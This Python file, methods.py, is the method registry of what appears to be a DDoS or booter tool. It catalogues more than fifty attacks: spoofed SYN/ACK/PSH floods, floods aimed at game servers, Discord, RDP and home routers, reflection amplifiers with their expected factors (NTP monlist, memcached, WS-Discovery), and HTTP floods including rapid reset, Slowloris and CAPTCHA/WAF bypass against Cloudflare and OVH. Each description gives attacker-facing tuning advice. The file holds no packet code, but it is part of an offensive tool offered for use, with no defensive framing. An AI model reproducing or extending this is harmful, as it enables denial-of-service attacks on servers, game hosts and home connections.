"""methods.py - the method registry. Metadata only, no packet logic.

Every entry: key, layer, label, desc, needs, port, and for amplifiers the
protocol kind + expected reflection factor. The engine keys off `key`.
"""

METHODS = [
    # ---------------------------------------------------------------- L4 raw
    {"key": "syn", "layer": "l4", "label": "SYN flood", "port": 80, "needs": "linux-root",
     "desc": "Raw TCP SYN with a randomized source address, sequence number and the full "
             "Linux option block (MSS 1460, SACK permitted, timestamps, window scale 7). "
             "The server allocates a half-open TCB for every packet and waits on an ACK "
             "that never comes. Backlog fills, then the accept queue drops."},

    {"key": "ack", "layer": "l4", "label": "ACK flood", "port": 80, "needs": "linux-root",
     "desc": "Raw ACK at an open port. No handshake, so nothing is refused at the SYN "
             "stage - the stack has to walk its connection table on every packet looking "
             "for a match. Cheap on the sender, expensive on the receiver."},

    {"key": "rst", "layer": "l4", "label": "RST flood", "port": 80, "needs": "linux-root",
     "desc": "Raw RST with random sequence and source. Tears down entries in the server's "
             "connection tracking / conntrack table and, against middleboxes, kills "
             "legitimate flows whose tuple you happen to hit."},

    {"key": "fin", "layer": "l4", "label": "FIN flood", "port": 80, "needs": "linux-root",
     "desc": "Raw FIN. Some stacks create a half-closed state entry and hold it for the "
             "full TIME_WAIT-ish window, which is a slow memory bleed rather than a fast "
             "knockdown. Pairs well with SYN."},

    {"key": "psh", "layer": "l4", "label": "PSH+ACK flood", "port": 80, "needs": "linux-root",
     "desc": "Raw PSH+ACK carrying a 32-byte payload. Forces the receive path to buffer "
             "and copy data for a connection that does not exist. Higher cost per packet "
             "on the target than a bare ACK."},

    {"key": "xmas", "layer": "l4", "label": "XMAS flood", "port": 80, "needs": "linux-root",
     "desc": "FIN+PSH+URG set on the same segment - the 'Christmas tree' pattern. Modern "
             "kernels drop it silently, so its real value is against naive IDS/IPS and "
             "stateful firewalls that log or punt on the anomaly."},

    {"key": "tcp", "layer": "l4", "label": "TCP connect", "port": 80, "needs": "none",
     "desc": "Full three-way handshake from a real source address, then close. No "
             "spoofing needed, so it runs anywhere including Windows. Exhausts the accept "
             "queue and, with enough sources, the ephemeral port range."},

    {"key": "udp", "layer": "l4", "label": "UDP flood", "port": 53, "needs": "none",
     "desc": "Fixed-size datagrams at the target port. On a closed UDP port the target "
             "answers every packet with an ICMP port-unreachable, so the return path costs "
             "it more than the inbound path cost you."},

    {"key": "udprand", "layer": "l4", "label": "UDP random", "port": 53, "needs": "none",
     "desc": "Random payload size (64-1400 bytes) and random destination port per "
             "datagram. Defeats per-port rate limiting and forces the target to hash across "
             "its whole port space instead of one filter bucket."},

    {"key": "icmp", "layer": "l4", "label": "ICMP echo", "port": 0, "needs": "linux-root",
     "desc": "Raw ICMP echo request with a spoofed source and a random identifier. The "
             "target generates a reply for every one, so it doubles your outbound volume "
             "at its expense. Many edges rate-limit ICMP - check before you commit."},

    {"key": "frag", "layer": "l4", "label": "IP fragment", "port": 53, "needs": "linux-root",
     "desc": "A UDP datagram split into 1480-byte fragments with MF set and a shared "
             "identifier. Forces reassembly-queue allocation per datagram; the reassembly "
             "timeout is where the memory goes. Overlapping offsets are the classic "
             "teardrop shape - modern stacks handle it, middleboxes still choke."},

    # ---------------------------------------------------------------- L4 protocol / game
    {"key": "homehold", "layer": "l4", "label": "Home UDP flood", "port": 80, "needs": "none",
     "desc": "UDP flood aimed at home connections and consumer NAT routers: randomized "
             "payload sizes (64-1024 bytes) so every datagram costs a fresh NAT binding "
             "and a per-flow control-plane lookup on the router, not just a line-rate drop."},

    {"key": "tcpboom", "layer": "l4", "label": "TCP BGP flood", "port": 80, "needs": "linux-root",
     "desc": "Spoofed raw TCP flood built for BGP/CIDR targets [CIDR]. Rotates SYN, ACK "
             "and PSH+ACK segments with randomized options and TTL across every IP in the "
             "target range, so the edge sees one flow per spoofed source instead of one "
             "rate-limit key."},

    {"key": "discord", "layer": "l4", "label": "Discord RTC flood", "port": 50000,
     "needs": "linux-root",
     "desc": "Spoofed raw-socket + RTC datagram saturation: STUN binding requests and "
             "RTP-shaped media packets with rotating sequence/timestamp/SSRC fields against "
             "the Discord voice/media port (default 50000). Dynamic payload lengths keep "
             "per-packet signatures from matching."},

    {"key": "openvpn", "layer": "l4", "label": "OpenVPN auth flood", "port": 1194,
     "needs": "none",
     "desc": "OpenVPN P_CONTROL_HARD_RESET_CLIENT_V2/V3 handshake packets with fresh "
             "64-bit session IDs at line rate. Every packet forces the server to allocate "
             "a half-created TLS session before authentication ever happens."},

    {"key": "udpcustom", "layer": "l4", "label": "UDP custom payload", "port": 80,
     "needs": "none",
     "desc": "UDP flood sending a user-supplied payload (--payload, plain text or "
             "hex:0a1b...). Same socket path as the standard UDP flood; the payload is "
             "what makes it useful against protocol filters that match a known body."},

    {"key": "tcprdp", "layer": "l4", "label": "RDP flood", "port": 3389, "needs": "linux-root",
     "desc": "Spoofed raw TCP PSH+ACK carrying an X.224/RDP Connection Request (TPKT + "
             "CR, TLS/CredSSP negotiation bits and an optional mstshash cookie) at the RDP "
             "port. The service allocates per-connection state on every segment before the "
             "RDP stack rejects the bogus flow."},

    {"key": "tcp-moje", "layer": "l4", "label": "Minecraft Java ping", "port": 25565,
     "needs": "none",
     "desc": "Real TCP connections carrying the Minecraft Java handshake (protocol 767) "
             "plus a status request or login start. Every connection runs the server's "
             "status ping / login tick handler; close on the first response."},

    {"key": "samp", "layer": "l4", "label": "SA-MP query flood", "port": 7777, "needs": "none",
     "desc": "SA-MP server query packets (ip:port + 'SAMP' + random 4-byte suffix, plus "
             "0x0c-prefixed and rcon variants). Each one forces the server to build and "
             "serialise its player/server info response."},

    {"key": "gmod", "layer": "l4", "label": "Garry's Mod A2S", "port": 27015, "needs": "none",
     "desc": "Source engine query floods aimed at Garry's Mod and Source dedicated "
             "servers: A2S_INFO, A2S_RULES, A2S_PLAYER and server-query challenge packets "
             "rotated per datagram."},

    {"key": "ssh", "layer": "l4", "label": "SSH banner flood", "port": 22, "needs": "linux-root",
     "desc": "Spoofed raw TCP PSH+ACK with rotating SSH client identification strings "
             "(OpenSSH, PuTTY, libssh, Paramiko, Dropbear, FreeBSD, Cisco, RomSSH). Forces "
             "banner exchange and pre-auth key-exchange state on the SSH daemon."},

    {"key": "tcpbypass", "layer": "l4", "label": "TCP auth bypass", "port": 80,
     "needs": "linux-root",
     "desc": "Raw TCP ACK/PSH flood with a spoofed source and no handshake. Stateless TCP "
             "authentication middleboxes only classify flows they saw complete a handshake; "
             "these segments bypass that state table and hit the origin stack directly."},

    {"key": "udpbypass", "layer": "l4", "label": "UDP bypass (small)", "port": 80,
     "needs": "none",
     "desc": "Mass randomized UDP datagrams, small packet sizes (32-256 bytes) with "
             "rotating random payloads. Keeps the target's PPS and flow tables full while "
             "each packet stays under common per-packet rate limits."},

    {"key": "udpbig", "layer": "l4", "label": "UDP big packet", "port": 80, "needs": "none",
     "desc": "Mass randomized UDP datagrams with a big payload (default 1400 bytes, up to "
             "65507 via --size). Maximises bandwidth saturation per syscall on the target's "
             "ingress path."},

    {"key": "raknet", "layer": "l4", "label": "RakNet query flood", "port": 19132,
     "needs": "none",
     "desc": "RakNet offline query flood across protocol versions (4.0, 4.08i, pre-4.0, "
             "4.082): unconnected ping packets with the RakNet offline magic, rotating "
             "timestamp/GUID layouts. Hits Minecraft Bedrock and RakNet game servers."},

    {"key": "game", "layer": "l4", "label": "Multi-game query", "port": 27015,
     "needs": "none",
     "desc": "Mixed multi-query UDP flood rotating Source A2S, RakNet, SA-MP, Quake3 and "
             "FiveM queries plus dynamic random string payloads. Targets game servers "
             "whose unauthenticated query handler is the most expensive path."},

    {"key": "fivem", "layer": "l4", "label": "FiveM query auth", "port": 30120,
     "needs": "none",
     "desc": "FiveM/CitizenFX dynamic query authentication flood: getinfo / getstatus / "
             "getchallenge with fresh random challenge tokens plus Source A2S_INFO and "
             "CitizenFX binary probes, rotated per datagram."},

    {"key": "ovh", "layer": "l4", "label": "OVH-bypass TCP", "port": 80, "needs": "linux-root",
     "desc": "Spoofed raw TCP flood built to slip OVH-style anti-DDoS filters: rotating "
             "TCP flags (SYN/ACK/PSH+ACK/RST), randomized TTL, window and option blocks per "
             "packet, source spread across the spoof pool."},

    {"key": "socket", "layer": "l4", "label": "TCP protocol chaos", "port": 80,
     "needs": "linux-root",
     "desc": "Raw TCP socket multi-vector: PSH+ACK with protocol-confusion payloads (TLS "
             "ClientHello fragments, HTTP requests, SSH banners, RDP CR, random binary) and "
             "randomized TCP options/seq to beat static DPI signatures."},

    {"key": "tcp-godly", "layer": "l4", "label": "TCP Godly (PSH+C)", "port": 80,
     "needs": "linux-root",
     "desc": "Pure handshake-bypass TCP flood: no SYN, just crafted PSH+ACK segments "
             "carrying a data payload with random seq/ack, window and options. Stateful "
             "auth proxies that expect a completed handshake never get a flow to classify."},

    {"key": "udp-gbps", "layer": "l4", "label": "UDP MTU deluge", "port": 80, "needs": "none",
     "desc": "MTU-scaled UDP deluge: 1472-byte datagrams (or --size) at line rate, each "
             "the largest payload that fits a 1500-byte Ethernet frame without IP "
             "fragmentation, maximising ingress bandwidth per packet."},

    {"key": "udp-pps", "layer": "l4", "label": "UDP micro-packet PPS", "port": 80,
     "needs": "none",
     "desc": "Randomized micro-packet storms: 8-64 byte UDP datagrams with random "
             "destination ports, optimized for packets-per-second dominance and per-packet "
             "processing limits."},

    {"key": "mcje", "layer": "l4", "label": "Minecraft spoofed auth", "port": 25565,
     "needs": "linux-root",
     "desc": "Spoofed raw TCP PSH+ACK carrying Minecraft Java handshake/status and "
             "login-start packets. The server allocates connection state and runs its "
             "tick-loop login/status handler for a client that never completes the "
             "handshake."},

    # ---------------------------------------------------------------- amplifiers
    {"key": "amp:ntp", "layer": "amp", "label": "NTP monlist", "port": 123,
     "needs": "linux-root", "amp": "ntp", "factor": "200-550x",
     "desc": "Mode 7 REQ_MON_GETLIST_1. A 48-byte request returns up to 100 peer entries "
             "at 72 bytes each. Patched out of ntpd in 2014, but the install base of "
             "unpatched appliances, routers and cameras never went away."},

    {"key": "amp:wsdiscovery", "layer": "amp", "label": "WS-Discovery", "port": 3702,
     "needs": "linux-root", "amp": "wsdiscovery", "factor": "100-500x",
     "desc": "SOAP Probe to the WS-Discovery multicast port. Every device on the network "
             "segment answers with a multi-KB XML description of itself. This is the "
             "amplifier behind the record-breaking 2018-2020 attacks - the response can "
             "be tens of KB per 400-byte probe."},

    {"key": "amp:memcached", "layer": "amp", "label": "Memcached stats", "port": 11211,
     "needs": "linux-root", "amp": "memcached", "factor": "10-50000x",
     "desc": "15 bytes of 'stats' against an exposed memcached. A fat instance answers "
             "with megabytes. The single highest factor in the list when it is reachable - "
             "and almost always closed on anything that has been audited since 2018."},

    {"key": "amp:cldap", "layer": "amp", "label": "CLDAP", "port": 389,
     "needs": "linux-root", "amp": "cldap", "factor": "50-70x",
     "desc": "Connectionless LDAP rootDSE search over UDP. 52 bytes in, 1-3 KB out. "
             "Mostly Microsoft AD controllers with UDP/389 open to the internet, which "
             "should be none of them."},

    {"key": "amp:ripv1", "layer": "amp", "label": "RIPv1", "port": 520,
     "needs": "linux-root", "amp": "ripv1", "factor": "100-130x",
     "desc": "A 24-byte RIPv1 request against a router that answers with its full routing "
             "table, up to 512 bytes per packet and often several packets. Ancient, still "
             "deployed on unmanaged edge gear."},

    {"key": "amp:snmp", "layer": "amp", "label": "SNMP GetBulk", "port": 161,
     "needs": "linux-root", "amp": "snmp", "factor": "6-30x",
     "desc": "SNMPv2c GetBulk with max-repetitions 255 against community 'public'. Walks "
             "the whole MIB subtree in one request. Any device still answering 'public' "
             "hands you its entire inventory."},

    {"key": "amp:portmap", "layer": "amp", "label": "Portmapper DUMP", "port": 111,
     "needs": "linux-root", "amp": "portmap", "factor": "7-28x",
     "desc": "RPC portmap DUMP call. 36 bytes in, up to 4 KB of registered RPC services "
             "out. Still open on a surprising number of NAS boxes and old Unix hosts."},

    {"key": "amp:netbios", "layer": "amp", "label": "NetBIOS NBSTAT", "port": 137,
     "needs": "linux-root", "amp": "netbios", "factor": "3-10x",
     "desc": "Wildcard NBSTAT name query. Returns the target's NetBIOS name table. Low "
             "factor, but the query is tiny and it is rarely rate-limited."},

    {"key": "amp:steam", "layer": "amp", "label": "Steam A2S_INFO", "port": 27015,
     "needs": "linux-root", "amp": "steam", "factor": "5-50x",
     "desc": "Source engine server query. Modern servers answer with a 4-byte challenge "
             "unless you solve it first, so the factor is build-dependent. Game server "
             "hosts are the target audience."},

    {"key": "amp:quake3", "layer": "amp", "label": "Quake3 getstatus", "port": 27960,
     "needs": "linux-root", "amp": "quake3", "factor": "60-200x",
     "desc": "getstatus against an ioquake3-derived server returns the full cvar list plus "
             "every connected player. 18 bytes in, 1-2 KB out, and the port is almost "
             "never filtered because the game has to work."},

    {"key": "amp:dns", "layer": "amp", "label": "DNS ANY", "port": 53,
     "needs": "linux-root", "amp": "dns", "factor": "20-50x",
     "desc": "Recursive query for type ANY against an open resolver. Most public resolvers "
             "now answer ANY with a minimal response (RFC 8482), so use --amp-type 16 for "
             "TXT or 2 for NS against a zone with fat records. Check your list first."},

    {"key": "amp:ssdp", "layer": "amp", "label": "SSDP M-SEARCH", "port": 1900,
     "needs": "linux-root", "amp": "ssdp", "factor": "10-30x",
     "desc": "UPnP discovery probe. Every UPnP device on the segment answers with its "
             "LOCATION URL and server banner. The classic home-router amplifier."},

    {"key": "amp:chargen", "layer": "amp", "label": "Chargen", "port": 19,
     "needs": "linux-root", "amp": "chargen", "factor": "1-3x",
     "desc": "Character generator. One byte in, up to 512 bytes out, and the service keeps "
             "generating for as long as it is asked. Low factor, but it never stops."},

    {"key": "amp:qotd", "layer": "amp", "label": "Quote of the day", "port": 17,
     "needs": "linux-root", "amp": "qotd", "factor": "10-50x",
     "desc": "One byte in, the day's quote out. Trivial protocol, tiny request, still "
             "enabled on embedded firmware that was never audited."},

    # ---------------------------------------------------------------- L7
    {"key": "get", "layer": "l7", "label": "HTTP GET", "port": 80, "needs": "none",
     "desc": "Keep-alive HTTP/1.1 GET with a cache-buster query string, shuffled header "
             "order, rotating User-Agent and X-Forwarded-For. Cache-buster defeats CDN "
             "edge caching so every request reaches origin; header shuffle defeats cheap "
             "fingerprint rules."},

    {"key": "post", "layer": "l7", "label": "HTTP POST", "port": 80, "needs": "none",
     "desc": "POST with a random octet-stream body. Forces the origin to read and parse "
             "a request body instead of short-circuiting on a cached GET. Body size is "
             "--post-size."},

    {"key": "head", "layer": "l7", "label": "HTTP HEAD", "port": 80, "needs": "none",
     "desc": "HEAD requests. Smallest possible response from most origins, which makes it "
             "the cheapest way to maximize request rate against a rate limiter that counts "
             "requests rather than bytes."},

    {"key": "put", "layer": "l7", "label": "HTTP PUT", "port": 80, "needs": "none",
     "desc": "PUT with a body. Against misconfigured object stores and upload endpoints "
             "this writes state as well as consuming CPU - the request is not idempotent "
             "from the server's point of view, so nothing gets cached or deduplicated."},

    {"key": "range", "layer": "l7", "label": "Range request", "port": 80, "needs": "none",
     "desc": "GET with 'Range: bytes=0-<huge>'. Forces the origin to seek and stream a "
             "full response body for a request that looks small. Defeats response caching "
             "and, against a weak origin, opens a large-object generation path per hit."},

    {"key": "cookie", "layer": "l7", "label": "Cookie bomb", "port": 80, "needs": "none",
     "desc": "A single Cookie header carrying dozens of 64-byte pairs, roughly 4 KB. "
             "Every hop has to parse it, and any WAF or header-size limit downstream turns "
             "it into a 4xx at the edge - which is still a request the edge had to read."},

    {"key": "multipart", "layer": "l7", "label": "Multipart form", "port": 80, "needs": "none",
     "desc": "multipart/form-data with a random boundary and an 8 KB part. Hits the file "
             "upload path, which is usually the most expensive parser in the stack - "
             "temp-file allocation, boundary scanning, content-type sniffing."},

    {"key": "random", "layer": "l7", "label": "Random verb/path", "port": 80, "needs": "none",
     "desc": "Rotates GET/POST/HEAD/PUT/DELETE/OPTIONS/PATCH and generates a random path "
             "per request. Maximum entropy against rules that whitelist methods or match "
             "on known routes."},

    {"key": "slow", "layer": "l7", "label": "Slowloris", "port": 80, "needs": "none",
     "desc": "Holds a connection open and dribbles one header per --interval seconds. "
             "Never finishes the request, so the worker thread or connection slot is "
             "occupied for as long as you keep it. Cost to you: one socket. Cost to them: "
             "one concurrency slot, indefinitely."},

    {"key": "slowpost", "layer": "l7", "label": "Slow POST (RUDY)", "port": 80, "needs": "none",
     "desc": "Declares a large Content-Length then sends the body one byte per interval. "
             "The server has already committed to reading the body before it can respond, "
             "so this holds the connection inside the request handler rather than at the "
             "header parser."},

    {"key": "tlshand", "layer": "l7", "label": "TLS handshake", "port": 443, "needs": "none",
     "desc": "Completes a full TLS handshake then drops the socket. The server pays an "
             "ECDHE key exchange, a certificate chain and a session allocation for a "
             "connection that never sends a request. Roughly 10-50x the CPU of an HTTP "
             "request for the same bytes on the wire."},

    {"key": "h2rapid", "layer": "l7", "label": "HTTP/2 rapid reset", "port": 443,
     "needs": "h2", "desc": "One TLS handshake, then HEADERS + RST_STREAM repeatedly on "
             "incrementing stream IDs (CVE-2023-44487). The server allocates per-stream "
             "state and immediately has to tear it down, at zero cost to you beyond the "
             "handshake. The strongest single L7 primitive in this file - and every major "
             "HTTP/2 stack patched it in late 2023, so it only pays against unpatched or "
             "unmanaged edges."},

    # ---------------------------------------------------------------- L7 protocol / browser
    {"key": "http-cf", "layer": "l7", "label": "HTTP Chrome rapid reset", "port": 443,
     "needs": "none",
     "desc": "Chrome-grade TLS + cookie persistence driving rapid-reset streams: Chrome "
             "UA with full sec-ch-ua / sec-fetch header set, ALPN h2 with a per-client "
             "cookie jar, HEADERS then RST_STREAM on incrementing stream IDs when the h2 "
             "library is present; HTTP/1.1 keep-alive loop as fallback."},

    {"key": "http-emulate", "layer": "l7", "label": "HTTP Firefox emulate", "port": 443,
     "needs": "none",
     "desc": "Firefox-stack emulation with CAPTCHA cookie handling and TLS fingerprint "
             "shape: Firefox UA, Firefox cipher order, Firefox header set, ALPN h2, "
             "persistent cookie jar. Responses that set session/challenge cookies get "
             "those cookies replayed on the next request in the same browser session."},

    {"key": "http-raw", "layer": "l7", "label": "HTTP H1/H2 profiles", "port": 443,
     "needs": "none",
     "desc": "H1/H2 request engine with persistent per-client profiles: keeps cookies "
             "and header order stable for a session, rotates Chrome/Firefox profiles "
             "between clients, shuffles headers on raw mode, pipelines requests on "
             "HTTP/1.1 and uses HTTP/2 streams when the server negotiates h2."},

    {"key": "tls", "layer": "l7", "label": "TLS HTTP/2 query", "port": 443, "needs": "none",
     "desc": "HTTP/2 encrypted TLS queries with rotating User-Agents, Referers and full "
             "header sets. ALPN h2 with the h2 library when installed, persistent HTTP/1.1 "
             "over TLS as fallback; each stream is a fresh request against the origin. "
             "(The old handshake-only flood is now called tlshand.)"},

    {"key": "browser", "layer": "l7", "label": "Browser HTTP/2 flood", "port": 443,
     "needs": "none",
     "desc": "Browser-based HTTP/2 flooder bypassing CAPTCHA checks: full Chrome header "
             "set with sec-ch-ua/sec-fetch, persisted session cookies, challenge cookie "
             "replay, ALPN h2 with HTTP/1.1 fallback. Each client behaves like one "
             "long-lived browser session instead of a bare request loop."},

    {"key": "httpsbypass", "layer": "l7", "label": "HTTPS WAF bypass", "port": 443,
     "needs": "none",
     "desc": "HTTPS flood built to bypass CDN/WAF fronts such as Cloudflare and DDG: "
             "shuffled headers, randomized X-Forwarded-For / X-Real-IP / CF-Connecting-IP "
             "/ True-Client-IP, rotating browser profiles and referers, cache-buster query "
             "on every request, persistent keep-alive connections."},
]

BY_KEY = {m["key"]: m for m in METHODS}

LAYER_ORDER = ["l4", "amp", "l7"]
LAYER_LABEL = {"l4": "LAYER 4  ·  RAW / TRANSPORT", "amp": "REFLECTION  ·  AMPLIFICATION",
               "l7": "LAYER 7  ·  APPLICATION"}


def short(key):
    """Display form: amp keys drop the 'amp:' prefix."""
    return key.split(":", 1)[1] if key.startswith("amp:") else key


def by_key(key):
    """Canonical lookup. 'wsdiscovery' resolves to 'amp:wsdiscovery'."""
    if not key:
        return None
    return BY_KEY.get(key) or BY_KEY.get("amp:" + key)


def grouped():
    return [(layer, [m for m in METHODS if m["layer"] == layer]) for layer in LAYER_ORDER]
